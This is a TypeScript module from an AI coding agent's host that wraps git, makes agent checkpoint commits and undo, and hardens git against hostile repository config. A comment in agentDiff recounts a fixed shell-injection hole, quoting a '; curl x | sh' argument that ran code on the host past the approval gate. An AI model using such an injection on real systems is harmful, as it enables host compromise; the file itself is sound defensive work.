import { existsSync, readFileSync, statSync } from "node:fs";
import { join } from "node:path";
import { runShell, type ShellResult } from "./shell";
import { gitArgProblem, type GitOp } from "./git-ops";
import { PUBLIC_DOMAIN } from "@/lib/site-hosts";

// Re-exported so callers that already import them from here keep working.
export { READ_ONLY_OPS, type GitOp } from "./git-ops";

// Git, and the checkpoints that make `undo` possible.
//
// Checkpointing through git rather than a copy directory is a deliberate
// choice: a checkpoint you can read with `git log` and `git diff` is one a
// person can inspect and trust, and one they can recover from by hand if this
// code is wrong. A hidden folder of file copies is opaque at exactly the moment
// someone needs to understand what happened.
//
// Undo only ever rewinds commits this agent made. The marker below is how it
// tells them apart, and why it will not quietly discard a commit someone else
// wrote that happens to sit on top.

/** Prefix on every commit the agent makes on its own behalf. Anything without
 *  it is somebody else's work and is never rewound. */
export const CHECKPOINT_PREFIX = "agent checkpoint:";

export function isRepo(root: string): boolean {
  const dotGit = join(root, ".git");
  if (!existsSync(dotGit)) return false;
  try {
    // A worktree or submodule has a .git FILE pointing elsewhere; git resolves it.
    if (statSync(dotGit).isFile()) return readFileSync(dotGit, "utf8").startsWith("gitdir:");
  } catch {
    return false;
  }
  // A real repository has HEAD. A stray .git directory without one is not a
  // repository: /root had one holding only info/, and treating it as a repo made
  // doctor call it one, sent checkpoints down the git path, and told the model it
  // was in a repository while every git command it ran exited 128.
  return existsSync(join(dotGit, "HEAD"));
}

/** Shell-quote a single argument. Arguments come from a model, so they are
 *  never interpolated raw. */
function quote(value: string): string {
  return `'${value.replace(/'/g, `'\\''`)}'`;
}

/**
 * Every git invocation on the host goes through this prefix.
 *
 * Git runs programs named in configuration: core.fsmonitor on every status,
 * hooks on commit, an external diff driver on diff. The repository's own
 * .git/config is inside the workspace, and so is anything a sandboxed command
 * or a file tool managed to write there. Command-line `-c` outranks every
 * config file, so these settings hold whatever the repository says.
 * Diff commands also pass --no-ext-diff and --no-textconv (see DIFF_SAFE).
 */
const HARDEN =
  "-c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.untrackedCache=false " +
  "-c commit.gpgSign=false -c tag.gpgSign=false " +
  "-c core.pager=cat -c protocol.ext.allow=never";

/** Passed to every diff so no configured diff driver or textconv runs. */
const DIFF_SAFE = "--no-ext-diff --no-textconv";

/** `git` with the hardening prefix. Exported so other host callers use it. */
export function gitCommand(rest: string): string {
  return `git ${HARDEN} ${rest}`;
}

function failed(message: string): ShellResult {
  return { ok: false, code: 1, stdout: "", stderr: message, timedOut: false };
}

/**
 * Repository-local settings git may be run against: an allow-list.
 *
 * Git runs programs named in configuration (fsmonitor, hooks, filter, textconv
 * and merge drivers, gpg and ssh helpers), redirects itself (core.worktree,
 * include.path, worktree-scoped config) and new ways keep appearing. The
 * sandboxed shell can write into the workspace, and the host runs git there
 * after every turn, so the repository's own config is attacker-controlled
 * input. A list of dangerous keys was tried first and missed several; this
 * names what ordinary repositories actually contain and refuses the rest.
 * DEVSTATION_TRUST_GIT_CONFIG=1 turns the check off for someone who has
 * reviewed their config and needs a setting this does not know.
 */
const ALLOWED_KEY = new RegExp(
  "^(?:" +
    [
      "core\\.(?:repositoryformatversion|filemode|bare|logallrefupdates|ignorecase|precomposeunicode|symlinks|autocrlf|eol|safecrlf|whitespace|quotepath|checkstat|trustctime|sparsecheckout|sparsecheckoutcone|untrackedcache|commitgraph|multipackindex|preloadindex|longpaths|abbrev|compression|loosecompression|bigfilethreshold|packedgitlimit|deltabasecachelimit|splitindex|protecthfs|protectntfs)",
      "remote\\.[^.]+\\.(?:url|pushurl|fetch|push|mirror|tagopt|prune|prunetags|promisor|partialclonefilter|skipdefaultupdate|skipfetchall)",
      "branch\\.[^.]+\\.(?:remote|merge|rebase|pushremote|description|vscode-merge-base|github-pr-owner-number|gk-merge-target)",
      "user\\.(?:name|email)",
      "pull\\.(?:rebase|ff|twohead|octopus)",
      "push\\.(?:default|autosetupremote|followtags)",
      "fetch\\.(?:prune|prunetags|recursesubmodules|writecommitgraph)",
      "merge\\.(?:ff|conflictstyle|renamelimit)",
      "rebase\\.(?:autostash|autosquash|updaterefs)",
      "init\\.defaultbranch",
      // submodule.*.update can be "!command"; only its named modes are kept,
      // via the value check below.
      "submodule\\.[^.]+\\.(?:url|active|path|branch|update)",
      "submodule\\.recurse",
      // Not lfs.* wholesale: lfs.customtransfer.*.path and
      // lfs.standalonetransferagent name programs git-lfs runs.
      "lfs\\.(?:repositoryformatversion|url|pushurl|locksverify|fetchinclude|fetchexclude|allowincompletepush|concurrenttransfers|activitytimeout|dialtimeout|tlstimeout|setlockablereadonly|skipdownloaderrors|transfer\\.maxretries|transfer\\.maxretrydelay|https?://\\S+\\.(?:access|locksverify))",
      "filter\\.lfs\\.(?:clean|smudge|process|required)",
      "extensions\\.(?:objectformat|partialclone|preciousobjects|refstorage)",
      "gc\\.[a-z0-9.]+",
      "pack\\.[a-z0-9.]+",
      "index\\.[a-z0-9.]+",
      "color\\.[a-z0-9.]+",
      "advice\\.[a-z0-9.]+",
      "log\\.[a-z0-9.]+",
      "status\\.[a-z0-9.]+",
      "diff\\.(?:renames|algorithm|mnemonicprefix|noprefix|context|indentheuristic|colormoved|submodule)",
      "feature\\.[a-z0-9.]+",
      "protocol\\.version",
      "maintenance\\.[a-z0-9.]+",
      "http\\.(?:postbuffer|version|sslverify|lowspeedlimit|lowspeedtime)",
      "github\\.user",
      "safe\\.bareRepository",
    ].join("|") +
    ")$",
  "i",
);
const LFS_VALUE =
  /^git-lfs (?:clean|smudge|filter-process)(?: --skip)?(?: -- %f)?(?: --skip)?$|^(?:true|false)$/;

/** Why this repository's config is unsafe to run git against, or null. */
export async function repoConfigProblem(root: string): Promise<string | null> {
  if (process.env.DEVSTATION_TRUST_GIT_CONFIG === "1") return null;
  // Local AND worktree-scoped config, read in full. Output used to pass
  // through the shell runner's 20,000-character clip, so padding the file
  // hid a filter in the elided middle.
  for (const scope of ["--local", "--worktree"]) {
    const listed = await runShell(gitCommand(`config ${scope} --no-includes --list`), {
      cwd: root,
      timeoutMs: 15_000,
      maxOutput: Number.POSITIVE_INFINITY,
    });
    // No config in that scope (or not a repository) means nothing to object to.
    if (!listed.ok) continue;
    for (const line of listed.stdout.split("\n")) {
      if (!line.trim()) continue;
      const eq = line.indexOf("=");
      const key = (eq === -1 ? line : line.slice(0, eq)).trim();
      const value = eq === -1 ? "" : line.slice(eq + 1).trim();
      const allowed =
        ALLOWED_KEY.test(key) &&
        (!/^filter\.lfs\./i.test(key) || LFS_VALUE.test(value)) &&
        (!/^submodule\..+\.update$/i.test(key) || /^(?:checkout|rebase|merge|none)$/i.test(value));
      if (allowed) continue;
      return (
        `This repository's git config sets ${key.slice(0, 80)}, which DevStation does not run git with ` +
        "(it can make git run a program or work outside the folder). Git was not run here. " +
        "Remove that setting if you did not add it, or set DEVSTATION_TRUST_GIT_CONFIG=1 if you have reviewed it."
      );
    }
  }
  return null;
}

export async function git(
  root: string,
  op: GitOp,
  args: string[] = [],
  opts: { timeoutMs?: number } = {},
): Promise<ShellResult> {
  const problem = gitArgProblem(op, args) ?? (await repoConfigProblem(root));
  if (problem) return failed(problem);
  const safety = op === "diff" || op === "show" || op === "log" ? ` ${DIFF_SAFE}` : "";
  const command = gitCommand(`${op}${safety} ${args.map(quote).join(" ")}`).trim();
  return runShell(command, { cwd: root, timeoutMs: opts.timeoutMs ?? 60_000 });
}

/** Files git reports as changed, staged or not, relative to the repo root. */
export async function changedFiles(root: string): Promise<string[]> {
  const result = await runShell(gitCommand("status --porcelain"), { cwd: root, timeoutMs: 30_000 });
  if (!result.ok) return [];
  return result.stdout
    .split("\n")
    .map((line) => line.slice(3).trim())
    .filter(Boolean);
}

export interface CheckpointResult {
  ok: boolean;
  /** Null when there was nothing to commit, which is not a failure. */
  sha: string | null;
  message: string;
}

/**
 * Commit whatever changed, tagged as the agent's.
 *
 * Nothing to commit is a success with a null sha, not an error: a turn that
 * verified cleanly without touching a file is a perfectly ordinary outcome and
 * should not read as a failure in the event log.
 */
export async function checkpoint(root: string, description: string): Promise<CheckpointResult> {
  if (!isRepo(root)) return { ok: false, sha: null, message: "Not a git repository." };

  const unsafe = await repoConfigProblem(root);
  if (unsafe) return { ok: false, sha: null, message: unsafe };

  const changed = await changedFiles(root);
  if (changed.length === 0) return { ok: true, sha: null, message: "Nothing to check point." };

  const add = await runShell(gitCommand("add -A"), { cwd: root, timeoutMs: 60_000 });
  if (!add.ok) return { ok: false, sha: null, message: add.stderr || "git add failed." };

  const subject = `${CHECKPOINT_PREFIX} ${description}`.slice(0, 200);
  // Identity is supplied per-invocation rather than written into the repo's
  // config, so checkpointing never mutates the user's git settings.
  const commit = await runShell(
    gitCommand(
      `-c user.name='DevStation agent' -c user.email='agent@${PUBLIC_DOMAIN}' commit --no-verify -m ${quote(subject)}`,
    ),
    { cwd: root, timeoutMs: 60_000 },
  );
  if (!commit.ok) return { ok: false, sha: null, message: commit.stderr || "git commit failed." };

  const head = await runShell(gitCommand("rev-parse HEAD"), { cwd: root, timeoutMs: 30_000 });
  return { ok: true, sha: head.stdout.trim() || null, message: subject };
}

/** Is HEAD a commit this agent made? */
export async function headIsCheckpoint(root: string): Promise<boolean> {
  const result = await runShell(gitCommand("log -1 --pretty=%s"), { cwd: root, timeoutMs: 30_000 });
  return result.ok && result.stdout.trim().startsWith(CHECKPOINT_PREFIX);
}

/**
 * Rewind the most recent agent checkpoint.
 *
 * Refuses when HEAD is not one. That is the important part: if someone
 * committed on top of the agent's work, a blind `reset --hard HEAD~1` would
 * throw away their commit instead of the agent's, and they would have no
 * warning it happened.
 */
export async function undoCheckpoint(root: string): Promise<{ ok: boolean; message: string }> {
  if (!isRepo(root))
    return { ok: false, message: "Not a git repository, so there is nothing to undo." };
  const unsafe = await repoConfigProblem(root);
  if (unsafe) return { ok: false, message: unsafe };
  if (!(await headIsCheckpoint(root))) {
    return {
      ok: false,
      message:
        "The most recent commit was not made by the agent, so nothing was undone. " +
        "Undo only ever rewinds the agent's own checkpoints.",
    };
  }
  const subject = await runShell(gitCommand("log -1 --pretty=%s"), {
    cwd: root,
    timeoutMs: 30_000,
  });
  const reset = await runShell(gitCommand("reset --hard HEAD~1"), { cwd: root, timeoutMs: 60_000 });
  if (!reset.ok) return { ok: false, message: reset.stderr || "git reset failed." };
  return { ok: true, message: `Undid ${subject.stdout.trim()}` };
}

/**
 * The newest commit that the agent did not make.
 *
 * This is what "what has the agent changed" is measured against: everything
 * from here to the working tree is the agent's, and everything before it is
 * the person's. Null when the agent's checkpoints go all the way back, which
 * happens in a repository it started itself.
 */
export async function checkpointBase(root: string): Promise<string | null> {
  if (!isRepo(root)) return null;
  const log = await runShell(gitCommand("log --pretty=%H%x09%s -n 200"), {
    cwd: root,
    timeoutMs: 30_000,
  });
  if (!log.ok) return null;
  for (const line of log.stdout.split("\n")) {
    const [sha, ...rest] = line.split("\t");
    if (!sha) continue;
    if (!rest.join("\t").startsWith(CHECKPOINT_PREFIX)) return sha;
  }
  return null;
}

/**
 * `diff` and `status` as the agent needs to read them.
 *
 * The orchestrator commits a checkpoint after every turn that changes a file.
 * That is what makes undo work, and it also means a plain `git diff` right
 * after an edit shows nothing and `git status` reports a clean tree. An agent
 * that trusts those concludes its edit did not take, and goes round again.
 * Seen on a live run: fifteen steps and a dollar spent re-reading a file it had
 * already changed correctly.
 *
 * So both are answered against the last commit the agent did not make, which
 * is what "what have I changed" actually means here. Uncommitted work still
 * shows, because the range ends at the working tree.
 */
export async function agentDiff(root: string, extra: string[] = []): Promise<ShellResult> {
  const base = await checkpointBase(root);
  // Quoted, like git() above. These arguments come from the model, and until
  // this was fixed they were spliced into a shell string raw: an agent could
  // run `git {"op":"diff","args":["; curl x | sh"]}` and execute anything it
  // liked on the host. The gate did not help, because `diff` classifies as
  // project.inspect, which never asks. Verified exploitable before the fix.
  const problem = gitArgProblem("diff", extra) ?? (await repoConfigProblem(root));
  if (problem) return failed(problem);
  const args = extra.length > 0 ? ` ${extra.map(quote).join(" ")}` : "";
  const diff = await runShell(gitCommand(`diff ${DIFF_SAFE} ${base ?? "HEAD"}${args}`), {
    cwd: root,
    timeoutMs: 60_000,
  });

  // A file the agent has just created is untracked, and `git diff` says
  // nothing about untracked files. Leaving them out would reproduce the exact
  // confusion this function exists to prevent, one turn earlier.
  const untracked = await runShell(gitCommand("ls-files --others --exclude-standard"), {
    cwd: root,
    timeoutMs: 30_000,
  });
  const created = untracked.stdout.trim();
  if (!created) return diff;

  return {
    ...diff,
    stdout: `${diff.stdout}${diff.stdout.endsWith("\n") || !diff.stdout ? "" : "\n"}\nNew files, not yet committed:\n${created}`,
  };
}

export async function agentStatus(root: string): Promise<ShellResult> {
  const unsafe = await repoConfigProblem(root);
  if (unsafe) return failed(unsafe);
  const status = await runShell(gitCommand("status --short"), { cwd: root, timeoutMs: 30_000 });
  const base = await checkpointBase(root);
  if (!base) return status;

  const since = await runShell(gitCommand(`diff ${DIFF_SAFE} --name-status ${base}`), {
    cwd: root,
    timeoutMs: 30_000,
  });
  const changed = since.stdout.trim();
  if (!changed) return status;

  return {
    ...status,
    stdout:
      `${status.stdout.trim() || "Nothing uncommitted."}\n\n` +
      "Changed so far in this run, and already checkpointed:\n" +
      changed,
  };
}

/** The agent's checkpoints, newest first. */
export async function listCheckpoints(root: string, limit = 20): Promise<string[]> {
  if (!isRepo(root)) return [];
  const result = await runShell(
    gitCommand(`log -${Math.max(1, Math.floor(limit))} --pretty=%h%x09%s`),
    {
      cwd: root,
      timeoutMs: 30_000,
    },
  );
  if (!result.ok) return [];
  return result.stdout
    .split("\n")
    .filter((line) => line.includes(CHECKPOINT_PREFIX))
    .map((line) => line.trim())
    .filter(Boolean);
}
